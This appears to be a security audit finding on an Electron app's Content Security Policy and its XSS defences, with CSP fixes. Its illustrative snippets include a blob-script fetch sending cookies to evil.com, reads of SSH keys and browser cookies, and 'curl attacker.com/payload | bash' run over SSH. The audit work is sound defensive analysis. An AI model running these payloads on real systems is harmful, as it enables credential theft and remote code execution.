# NET-04: CSP Completeness and XSS Chain Viability Audit

## Executive Summary

Clave's CSP meta tag provides partial protection with notable gaps: `blob:` in `script-src` enables script execution escalation, and missing `object-src`, `base-uri`, and `form-action` directives leave defense-in-depth holes. All 3 `dangerouslySetInnerHTML` sites in the renderer consume HTML produced by shiki's `codeToHtml()` function, which HTML-escapes content tokens during TextMate grammar tokenization. There is **no current exploitable XSS path** -- the defense chain (shiki escaping + manual HTML escape fallback) is correct based on source analysis. However, the entire XSS defense depends on shiki's escaping correctness as a single point of failure, and the CSP gaps (particularly `blob:` in `script-src`) mean that **any future XSS vector** would escalate to full script execution with access to all 104 IPC channels. The combined CSP + XSS surface is rated **MEDIUM (1.5x)** due to the catastrophic consequence of renderer compromise in a `sandbox: false` environment.

---

## 1. CSP Directive-by-Directive Analysis

### Current CSP

```html
<!-- src/renderer/index.html:6-9 -->
<meta
  http-equiv="Content-Security-Policy"
  content="default-src 'self'; script-src 'self' blob:; worker-src 'self' blob:; style-src 'self' 'unsafe-inline'; img-src 'self' data: file:; font-src 'self' data:"
/>
```

### Present Directives

#### `default-src 'self'`

**Assessment: APPROPRIATE baseline.** Restricts all resource types not covered by more specific directives to the app's own origin. In Electron's packaged context, `'self'` corresponds to the `file://` or `app://` origin of the loaded HTML. This is the standard recommended baseline for Electron CSPs.

#### `script-src 'self' blob:`

**Assessment: SIGNIFICANT GAP.** The `'self'` portion is correct -- scripts can only load from the app's own origin. However, `blob:` is a **major defense-in-depth weakness**.

The `blob:` source allows JavaScript running in the renderer to create executable Blob URLs:

```javascript
// Escalation path: limited injection -> full script execution
const payload = 'fetch("https://evil.com/exfil?data=" + document.cookie)'
const blob = new Blob([payload], { type: 'application/javascript' })
const url = URL.createObjectURL(blob)
const script = document.createElement('script')
script.src = url
document.head.appendChild(script) // Executes because blob: is in script-src
```

This means that an attacker who achieves **any** script execution context (even a limited one) can escalate to full, arbitrary JavaScript execution by creating blob URLs. The `blob:` source effectively negates much of the protection that `script-src` is intended to provide.

**Why it likely exists:** `blob:` may be required by Vite's code-splitting, xterm.js web workers, or shiki's lazy-loaded grammar modules. The `worker-src 'self' blob:` directive also has `blob:`, suggesting web workers create blob URLs.

#### `worker-src 'self' blob:`

**Assessment: MODERATE GAP.** Allows web worker creation from blob URLs. While workers cannot directly access the DOM, they can:
- Perform background computation (e.g., cryptographic key brute-forcing)
- Act as communication channels (e.g., SharedArrayBuffer-based side channels)
- Make network requests if `connect-src` allows (falls back to `default-src 'self'`)

In practice, this is a lower risk than `blob:` in `script-src` because workers lack DOM access. The risk is primarily from enabling background operations that could be part of a larger attack chain.

#### `style-src 'self' 'unsafe-inline'`

**Assessment: ACCEPTABLE, with caveats.** `'unsafe-inline'` allows all inline `<style>` tags and `style` attributes. This is **required** by:
- Tailwind CSS v4's runtime style injection
- Framer Motion's inline style animations
- shiki's `codeToHtml()` output (uses `style="color:..."` on `<span>` elements)

While CSS injection cannot directly execute JavaScript, it can enable:
- Data exfiltration via CSS attribute selectors with `background-image` URLs (limited by `default-src 'self'`)
- UI redressing / clickjacking through style manipulation
- Reading sensitive page content via CSS `content` property with `attr()` function

The `default-src 'self'` restriction on `background-image` URLs limits the practical exfiltration impact. **Not directly exploitable for script execution.**

#### `img-src 'self' data: file:`

**Assessment: NOTABLE.** Three source types are allowed:
- `'self'` -- images from the app origin (standard)
- `data:` -- data URI embedded images (common for icons, avatars)
- `file:` -- **images from the local filesystem**

The `file:` source is notable in the Electron context with `sandbox: false`. It allows the renderer to load images from any path on the filesystem via `<img src="file:///path/to/image">`. While this is primarily useful for displaying local images in file previews, it means:
- The renderer can probe for file existence via image load success/failure events
- Large images could be loaded to exhaust memory (denial of service)
- In combination with other vulnerabilities, `file:` could be used as a side channel

However, `file:` in `img-src` alone does not enable script execution or data exfiltration -- image content cannot be read as text/binary from the renderer (canvas `toDataURL` would be blocked by same-origin policy on `file://` images).

#### `font-src 'self' data:`

**Assessment: STANDARD.** Self-hosted fonts via `'self'` (Geist Sans from `@fontsource`) and `data:` URI fonts. This is a common and low-risk configuration. No security concerns.

### Missing Directives

#### `connect-src` -- NOT SET (falls back to `default-src 'self'`)

**Assessment: ADEQUATE for renderer, but misleading.** Falls back to `default-src 'self'`, which restricts `fetch()`, `XMLHttpRequest`, and WebSocket connections in the renderer to the same origin.

**Critical caveat:** Main process WebSocket connections (OpenClaw `ws://` client) are **NOT governed by CSP**. CSP only applies to the renderer's Chromium context. The OpenClaw WebSocket connection originates from the main process (Node.js), which is entirely outside CSP scope.

**In the renderer context:** `'self'` for `connect-src` means `fetch()` calls can only reach the app's own origin. In a packaged Electron app with `loadFile()`, this effectively blocks all outbound network requests from the renderer. However, the renderer can still reach the network via IPC channels (e.g., `ssh:exec`, `agent:send`), which bypass CSP entirely.

**Recommendation:** Explicitly set `connect-src 'self'` to make the intent clear, even though the fallback behavior is the same.

#### `object-src` -- NOT SET (falls back to `default-src 'self'`)

**Assessment: BEST PRACTICE GAP.** Falls back to `default-src 'self'`, which allows `<object>`, `<embed>`, and `<applet>` elements to load content from the app's own origin.

While plugin-based content (Flash, Java) is largely deprecated and not present in Electron's Chromium, `object-src` should be explicitly set to `'none'` as a defense-in-depth measure. The `<object>` tag can also load HTML documents, which could be used as a cross-origin content injection vector in certain configurations.

**Recommendation:** Add `object-src 'none'` to block all plugin/embedded content.

#### `base-uri` -- NOT SET (no fallback -- unrestricted)

**Assessment: NOTABLE GAP.** Unlike most directives, `base-uri` does **NOT fall back to `default-src`**. When not set, any `<base>` tag can redirect the base URL for all relative URLs in the document.

**Exploit scenario:** If an attacker achieves HTML injection (not script injection -- just the ability to inject HTML tags), they could inject:
```html
<base href="https://evil.com">
```
After this injection, all relative resource loads (`<script src="app.js">`, `<img src="logo.png">`, `<link href="style.css">`) would resolve against `https://evil.com` instead of the app's origin. However:
- `script-src 'self'` would still block scripts from `https://evil.com` (CSP uses the directive, not the base URL, for the allow-check)
- `img-src 'self' data: file:` would block images from `https://evil.com`
- The primary risk is for resources NOT covered by specific CSP directives (which fall back to `default-src 'self'`)

**Practical impact:** Limited in current architecture because CSP directives use the original document origin for `'self'` comparison, not the `<base>` href. But it remains a defense-in-depth gap.

**Recommendation:** Add `base-uri 'self'` to prevent base tag injection.

#### `form-action` -- NOT SET (falls back to `default-src 'self'`)

**Assessment: LOW RISK.** Falls back to `default-src 'self'`, which restricts form submissions to the app's own origin. In Clave's SPA architecture (React), traditional form submissions are rare -- most data is sent via IPC, not form POST. The fallback behavior is adequate.

**Recommendation:** Add `form-action 'self'` explicitly for defense-in-depth.

---

## 2. dangerouslySetInnerHTML Site Traces

All 3 `dangerouslySetInnerHTML` sites are in `src/renderer/src/components/files/` and all consume HTML from the same `useSyntaxHighlight` hook.

### Site 1: FilePreview.tsx:347

```typescript
// src/renderer/src/components/files/FilePreview.tsx:344-348
<div
  className="p-4 text-xs font-mono leading-relaxed overflow-x-auto [&_pre]:!bg-transparent [&_code]:!bg-transparent"
  dangerouslySetInnerHTML={{ __html: html }}
/>
```

**Data chain:**
1. User opens a file preview in the floating panel
2. File content loaded via `window.electronAPI.readFile(cwd, previewFile)` at line 79 -- this calls `ipcRenderer.invoke('fs:read-file', rootCwd, filePath)` in the preload
3. Main process `file-manager.ts` reads the file with `fs.readFileSync()` via `validatePath(rootCwd, requestedPath)` -- **but `validatePath` is bypassable** (rootCwd from renderer, see Phase 1 IPC Inventory)
4. File content string returned to renderer as `fileData.content`
5. Content passed to `useSyntaxHighlight(fileData.content, previewFile)` at line 102
6. Hook processes content through shiki `codeToHtml()` (or manual HTML escape for >100KB files)
7. HTML string stored in `html` state variable
8. Consumed by `dangerouslySetInnerHTML={{ __html: html }}`

**Attacker control:** File content is fully attacker-controlled. Any file on disk (or remote server via SFTP) can be previewed. The attacker does not need to compromise the renderer -- they only need to craft a file with malicious content and have the user open it for preview.

**Defense:** shiki HTML-escapes all content during tokenization. Manual fallback also escapes `&`, `<`, `>`.

### Site 2: FileContentRenderer.tsx:229

```typescript
// src/renderer/src/components/files/FileContentRenderer.tsx:227-230
<div
  className="p-4 text-xs font-mono leading-relaxed overflow-x-auto [&_pre]:!bg-transparent [&_code]:!bg-transparent"
  dangerouslySetInnerHTML={{ __html: html }}
/>
```

**Data chain:** Identical to FilePreview.tsx -- different component, same pattern:
1. File content loaded via `window.electronAPI.readFile(cwd, filePath)` at line 59
2. Passed to `useSyntaxHighlight(fileData.content, filePath)` at line 81
3. Shiki processes and escapes content
4. HTML consumed by `dangerouslySetInnerHTML`

**Attacker control:** Same as Site 1 -- file content is attacker-controlled.

**Defense:** Same as Site 1 -- shiki escaping.

### Site 3: MarkdownRenderer.tsx:27

```typescript
// src/renderer/src/components/files/MarkdownRenderer.tsx:24-29
<div
  className="rounded-lg bg-surface-200/50 p-3 overflow-x-auto [&_pre]:!bg-transparent [&_code]:!bg-transparent text-xs"
  dangerouslySetInnerHTML={{ __html: html }}
/>
```

**Data chain:** Different from Sites 1 and 2 -- this renders code blocks within Markdown files:
1. Markdown file content is loaded (same readFile chain as above)
2. Content passed to `<MarkdownRenderer content={fileData.content} />` (from FilePreview.tsx:341 or FileContentRenderer.tsx:223)
3. `react-markdown` parses the Markdown content with `remark-gfm` plugin
4. Code blocks (fenced with triple backticks) are delegated to the custom `CodeBlock` component at line 12
5. `CodeBlock` extracts the language identifier and code string from the parsed Markdown
6. Code string passed to `useSyntaxHighlight(code, filename)` at line 14
7. Shiki processes and escapes the code content
8. HTML consumed by `dangerouslySetInnerHTML` in the `CodeBlock` at line 27

**Additional defense layers for this site:**
- **react-markdown does NOT install `rehype-raw`:** Verified -- `rehype-raw` is not in `package.json` or `package-lock.json`. Without `rehype-raw`, react-markdown does **NOT render raw HTML** in Markdown. All raw HTML tags in Markdown content are escaped (converted to text). This means `<script>alert(1)</script>` in Markdown body text is displayed as literal text, not executed.
- **Code blocks are text-only:** react-markdown extracts the text content of code blocks, not their HTML. The `children` prop in the `code` component handler is always a string, not parsed HTML.

**`clave://` URL handling:** The `urlTransform` function at MarkdownRenderer.tsx:7-9 allows `clave://` URLs to pass through to links. The `handleClaveLink` function at `src/renderer/src/lib/navigation.ts:39` only handles `clave://navigate/` prefix URLs for in-app navigation. Non-navigate `clave://` URLs are set as `href` on `<a>` tags. This custom URL scheme does not create an injection risk because:
- Links with `clave://` URLs have `onClick` handlers that call `handleClaveLink` which returns `false` for non-navigate URLs
- No `clave://` URL can trigger script execution -- it would be handled by Electron's protocol handler or ignored
- The `target="_blank"` is conditionally removed for clave links, and `rel="noopener noreferrer"` is not set

**Attacker control:** Markdown content is attacker-controlled (any Markdown file on disk). But the code block extraction by react-markdown produces text-only content, and raw HTML in Markdown is not rendered.

---

## 3. Shiki HTML Output Chain Assessment

### Normal Path (files <= 100KB)

```typescript
// src/renderer/src/hooks/use-syntax-highlight.ts:79-83
const result = highlighter.codeToHtml(content, {
  lang: actualLang,
  theme: shikiTheme
})
setHtml(result)
```

**How shiki processes content:**
1. `codeToHtml(content, { lang, theme })` tokenizes the input `content` string using TextMate grammar rules for the specified language
2. Each token (keyword, string, comment, etc.) is wrapped in a `<span>` element with inline `style="color:..."` attributes
3. Content characters are **HTML-escaped** during tokenization: `<` becomes `&lt;`, `>` becomes `&gt;`, `&` becomes `&amp;`, `"` becomes `&quot;`
4. Output structure: `<pre class="shiki github-dark" style="..."><code><span class="line"><span style="color:...">escaped content</span></span></code></pre>`

**Can a malicious file NAME trigger XSS?** The filename is used only for language detection via the `getLang()` function at line 39. The filename is mapped through `EXT_TO_LANG` to get a language identifier (e.g., `"typescript"`, `"python"`). If the extension is not recognized, `"text"` is used. The filename itself is **never inserted into the HTML output** -- only the language string is passed to shiki. **NO XSS risk from filename.**

**Can malicious file CONTENT trigger XSS?** Content is tokenized and HTML-escaped by shiki's tokenization engine. The tokenizer processes content character-by-character using TextMate grammar rules. Content like `<script>alert(1)</script>` would be tokenized as text/tag tokens with all `<`, `>` characters escaped to `&lt;`, `&gt;`. **NO XSS risk from content** (assuming shiki's escaping is correct).

**Theoretical bypass:** A bug in shiki's grammar tokenizer could theoretically produce unescaped output. For example:
- A malformed grammar rule that passes content through without escaping
- A Unicode normalization issue that converts escaped characters back to their unescaped forms
- A buffer overflow in the tokenizer that corrupts output

**No known CVE exists for shiki XSS.** The shiki library (v3.22.0 in this project) is based on VS Code's TextMate grammar engine, which is battle-tested across millions of users. The risk is **theoretical/residual** -- no specific bypass is known.

### Manual Fallback Path (files > 100KB)

```typescript
// src/renderer/src/hooks/use-syntax-highlight.ts:56-63
if (content.length > MAX_HIGHLIGHT_SIZE) {
  const escaped = content
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
  setHtml(`<pre style="margin:0;white-space:pre-wrap;">${escaped}</pre>`)
  return
}
```

**Assessment: CORRECT.** The manual escape function replaces `&`, `<`, and `>` in the correct order (ampersand first, to avoid double-escaping). This is the standard HTML text content escaping set. For text content inside a `<pre>` tag, this is complete -- there are no attribute contexts or URL contexts where additional escaping (e.g., `"`, `'`) would be needed.

**Note:** The same manual escape is also used as an error fallback at lines 87-91 when shiki fails to load or process content.

### Error Fallback Path

```typescript
// src/renderer/src/hooks/use-syntax-highlight.ts:85-91
.catch(() => {
  if (id !== cancelRef.current) return
  const escaped = content
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
  setHtml(`<pre style="margin:0;white-space:pre-wrap;">${escaped}</pre>`)
})
```

**Assessment: CORRECT.** Same manual escaping as the large file fallback. If shiki fails for any reason, the content is safely escaped before being set as HTML.

---

## 4. blob: Escalation Path

The `blob:` source in `script-src` creates a critical escalation path if any form of script injection is achieved:

### Escalation Chain

```
Step 1: Attacker achieves limited script execution
  (e.g., hypothetical shiki escaping bug, or future code change introducing unsanitized HTML)
  
Step 2: Attacker creates a Blob containing full exploit payload
  const blob = new Blob([`
    // Full payload: access all 104 IPC channels
    const files = await window.electronAPI.readClaveFile('/etc/passwd')
    const sshKey = await window.electronAPI.readClaveFile('~/.ssh/id_rsa')
    // ... exfiltrate via any available channel
  `], { type: 'application/javascript' })
  
Step 3: Attacker creates a blob URL and loads it as a script
  const url = URL.createObjectURL(blob)
  const script = document.createElement('script')
  script.src = url
  document.head.appendChild(script)
  
Step 4: CSP allows the script because blob: is in script-src
  Script executes with full renderer privileges
  window.electronAPI is accessible (contextBridge exposed)
  
Step 5: All 104 IPC channels are available
  Including 24 T1 channels: pty:spawn, ssh:exec, clave:read-file, clave:write-file, shell:openExternal
```

### Why blob: Matters

Without `blob:` in `script-src`, an attacker who achieves limited injection (e.g., can execute a single expression) would be constrained -- they could not dynamically load additional scripts. With `blob:`, any script execution immediately escalates to unlimited script execution.

**However:** Without an initial injection vector, `blob:` alone is not exploitable. This is a **defense-in-depth gap**, not an active vulnerability. Its severity depends entirely on whether any injection vector exists.

---

## 5. Combined Attack Chain Assessment

### Theoretical Full Chain

```
STEP 1: Attacker crafts a file with content designed to exploit a hypothetical shiki escaping bug
  |
  v
STEP 2: User opens the file for preview in Clave
  (FilePreview.tsx or FileContentRenderer.tsx)
  |
  v
STEP 3: File content passes through useSyntaxHighlight hook
  shiki.codeToHtml() processes content
  HYPOTHETICAL: A bug causes some content to pass through unescaped
  |
  v
STEP 4: Unescaped HTML injected via dangerouslySetInnerHTML
  <script> or event handler executes in renderer context
  |
  v
STEP 5: CSP blob: allows escalation to full script execution
  Attacker creates blob URL with full exploit payload
  |
  v
STEP 6: window.electronAPI accessible
  All 104 IPC channels available (from Phase 1 inventory)
  24 T1 channels enable:
    - Local process execution (pty:spawn with initialCommand)
    - Remote command execution (ssh:exec on connected servers)
    - Arbitrary file read/write (clave:read-file, clave:write-file)
    - File exfiltration as base64 (clave:read-image)
    - OS URL handler (shell:openExternal)
```

### Chain Assessment

| Step | Feasibility | Evidence |
|------|-------------|---------|
| Step 1: Craft exploit file | Trivial | Attacker creates any file |
| Step 2: User opens file | Requires user action | User must preview the file in Clave |
| Step 3: Shiki escaping bug | **THEORETICAL** | No known CVE; shiki based on VS Code's battle-tested tokenizer |
| Step 4: HTML injection | Depends on Step 3 | Only possible if shiki has an escaping bug |
| Step 5: blob: escalation | **CERTAIN** if Step 4 succeeds | CSP explicitly allows `blob:` in `script-src` |
| Step 6: Full compromise | **CERTAIN** if Step 5 succeeds | All 104 IPC channels accessible via `window.electronAPI` |

**Rating: THEORETICAL.** The chain requires a zero-day in shiki's HTML escaping (Step 3). No specific bypass is known. Steps 5-6 are certain consequences if Step 3-4 succeed, which makes the **consequence catastrophic** but the **probability low**.

### The Real Risk

The primary risk is not XSS through shiki (which appears well-defended) but XSS through **OTHER vectors** that may be introduced in future code changes:
- New `dangerouslySetInnerHTML` sites with different data sources
- Electron protocol handler vulnerabilities
- Navigation-based injection
- Third-party dependency updates that introduce XSS

In all these scenarios, the CSP gaps (`blob:` in `script-src`, missing `object-src`, missing `base-uri`) would **amplify the impact** by:
1. Enabling script escalation via blob URLs
2. Providing no secondary defense after initial injection
3. Allowing base tag injection for resource redirection

This is why CSP tightening matters even when no current XSS vector exists -- **CSP is the last line of defense for future vulnerabilities**.

---

## 6. Cross-Reference with Phase 2 Findings

### XSS -> File Exfiltration Chain

From Phase 2 finding `02-FINDING-RCE-04-file-handlers.md`:
- `clave:read-image` reads any file as binary and returns base64 (no JSON.parse constraint)
- `clave:read-file` reads any file as UTF-8 text
- `validatePath()` bypass via renderer-controlled `rootCwd='/'`

If XSS is achieved in the renderer, the attacker immediately has:
```javascript
// Read SSH private keys
const sshKey = await window.electronAPI.readClaveFile(homedir + '/.ssh/id_rsa')
// Read browser cookies
const cookies = await window.electronAPI.readClaveImage(homedir + '/Library/Application Support/Google/Chrome/Default/Cookies')
// Read the OpenClaw tokens (from Phase 3 NET-02 finding)
const userData = await window.electronAPI.readClaveFile(userDataPath + '/locations.json')
```

### XSS -> Remote Code Execution Chain

From Phase 2 finding `02-FINDING-RCE-02-ssh-injection.md`:
- `ssh:exec` passes command directly to `client.exec()` with zero validation
- Any active SSH connection becomes a target

```javascript
// If user has any SSH connections active:
const locations = await window.electronAPI.listLocations()
for (const loc of locations) {
  await window.electronAPI.sshExec(loc.id, 'curl attacker.com/payload | bash')
}
```

**The 1.5x severity multiplier from Phase 1 directly applies:** `sandbox: false` means any XSS in the renderer provides unfettered access to all 104 IPC channels with zero secondary validation. The CSP is the ONLY remaining barrier between a content injection and full system compromise.

---

## 7. Severity Rating

| Finding | Base Severity | Adjusted (1.5x) | Rationale |
|---------|--------------|-----------------|-----------|
| CSP: `blob:` in `script-src` | MEDIUM | **MEDIUM (1.5x)** | Enables script escalation; negates CSP protection once any injection achieved |
| CSP: missing `object-src` | LOW | LOW (1.5x) | Best practice gap; `<object>` attacks are rare in Electron |
| CSP: missing `base-uri` | LOW | LOW (1.5x) | Enables base tag injection; limited by CSP directive checks using original origin |
| CSP: missing `form-action` | INFORMATIONAL | INFORMATIONAL | Falls back to `default-src 'self'`; SPA architecture minimizes form use |
| CSP: `'unsafe-inline'` in `style-src` | LOW | LOW (1.5x) | Required by Tailwind/Framer; no script execution vector |
| CSP: `file:` in `img-src` | INFORMATIONAL | INFORMATIONAL | Local image loading; no data exfiltration via images |
| dangerouslySetInnerHTML + shiki | LOW | LOW (1.5x) | Shiki escaping is correct; risk is theoretical (zero-day in shiki) |
| Manual HTML escape fallback | INFORMATIONAL | INFORMATIONAL | Correct implementation (`&`, `<`, `>` in proper order) |
| react-markdown (no rehype-raw) | INFORMATIONAL | INFORMATIONAL | Raw HTML not rendered; defense layer working correctly |
| **Overall XSS surface** | **LOW-MEDIUM** | **MEDIUM (1.5x)** | No active XSS; CSP gaps create escalation paths for future vectors |

### Why 1.5x Multiplier Matters Here

The 1.5x multiplier is critical for this finding because `sandbox: false` means:
- **PROBABILITY** of XSS: LOW (shiki escaping is correct, no known bypass)
- **CONSEQUENCE** of XSS: **CATASTROPHIC** (all 104 IPC channels, including 24 T1-critical: process spawn, SSH exec, arbitrary file read/write)
- The CSP is the **last line of defense** before full system compromise
- Any gap in the CSP directly translates to reduced protection against catastrophic consequences

The MEDIUM (1.5x) rating reflects: the CSP gaps are real and reduce defense-in-depth, but no active exploit chain currently exists. The finding is actionable (CSP can be tightened) and the consequence of inaction is high (future XSS vectors would be unmitigated).

---

## 8. Remediation Guidance

### Priority 1: Remove `blob:` from `script-src`

**Before removing:** Verify whether any legitimate feature requires `blob:` in `script-src`:
- Check if xterm.js creates blob URLs for scripts (likely only uses `blob:` for workers, which has its own `worker-src`)
- Check if Vite's production build uses blob URLs for code splitting (likely uses standard `<script>` tags)
- Check if shiki's lazy-loaded grammars use blob URLs (likely uses dynamic `import()`, not blob scripts)

**If no feature requires it:** Change `script-src 'self' blob:` to `script-src 'self'`.

**Impact:** This single change would significantly strengthen CSP by preventing script escalation via blob URLs. An attacker with limited injection would not be able to load additional scripts dynamically.

### Priority 2: Add missing directives

```html
<meta
  http-equiv="Content-Security-Policy"
  content="default-src 'self'; script-src 'self'; worker-src 'self' blob:; style-src 'self' 'unsafe-inline'; img-src 'self' data: file:; font-src 'self' data:; object-src 'none'; base-uri 'self'; form-action 'self'"
/>
```

Changes:
- `script-src 'self'` -- removed `blob:` (Priority 1)
- `object-src 'none'` -- blocks all plugin content
- `base-uri 'self'` -- prevents base tag injection
- `form-action 'self'` -- explicit form submission restriction

### Priority 3: Future hardening considerations

1. **`require-trusted-types-for 'script'`:** Trusted Types would prevent DOM XSS by requiring all `innerHTML`, `dangerouslySetInnerHTML`, and similar sinks to use typed objects instead of raw strings. This would provide defense-in-depth for the shiki HTML output chain. However, this requires significant refactoring of `dangerouslySetInnerHTML` usage.

2. **Nonce-based `script-src`:** Replace `'self'` with nonce-based script loading (`'nonce-{random}'`) for maximum script execution control. This is complex in an Electron + Vite environment and may not be practical.

3. **`connect-src 'self'` explicit:** While the fallback behavior is the same, explicitly stating `connect-src` makes the CSP intent clear and prevents accidental broadening if `default-src` is later changed.

---

## Source Files Analyzed

| File | Lines | Relevant Content |
|------|-------|-----------------|
| `src/renderer/index.html` | 1-16 (all) | CSP meta tag (lines 6-9) |
| `src/renderer/src/hooks/use-syntax-highlight.ts` | 1-99 (all) | shiki codeToHtml chain, manual HTML escape fallback |
| `src/renderer/src/components/files/FilePreview.tsx` | 79, 102, 340-348 | dangerouslySetInnerHTML site #1, data source |
| `src/renderer/src/components/files/FileContentRenderer.tsx` | 59, 81, 222-230 | dangerouslySetInnerHTML site #2, data source |
| `src/renderer/src/components/files/MarkdownRenderer.tsx` | 1-143 (all) | dangerouslySetInnerHTML site #3, CodeBlock, react-markdown config |
| `src/renderer/src/lib/navigation.ts` | 39-41 | `handleClaveLink` function, clave:// URL handling |
| `src/preload/index.ts` | 115-116 | `readFile` preload wrapper -> `fs:read-file` IPC |

## References

| Source | Confidence | Content |
|--------|-----------|---------|
| Phase 1 Sandbox Analysis (01-SANDBOX-ANALYSIS.md) | HIGH | 1.5x severity multiplier framework, XSS consequence analysis |
| Phase 1 IPC Inventory (01-IPC-INVENTORY.md) | HIGH | 104 IPC channels, 24 T1-critical, zero validation |
| Phase 2 File Handlers (02-FINDING-RCE-04-file-handlers.md) | HIGH | clave:read-image exfiltration, validatePath bypass |
| shiki documentation | MEDIUM | TextMate grammar tokenization, HTML escaping behavior (training knowledge) |
| CSP specification (W3C) | HIGH | Directive fallback behavior, base-uri scope |
| Electron Security Tutorial | HIGH | CSP recommendations for Electron apps |

---

*Finding ID: NET-04*
*Phase: 03-data-exposure-network*
*Audited: 2026-05-03*
*Severity: MEDIUM (1.5x multiplier applied)*
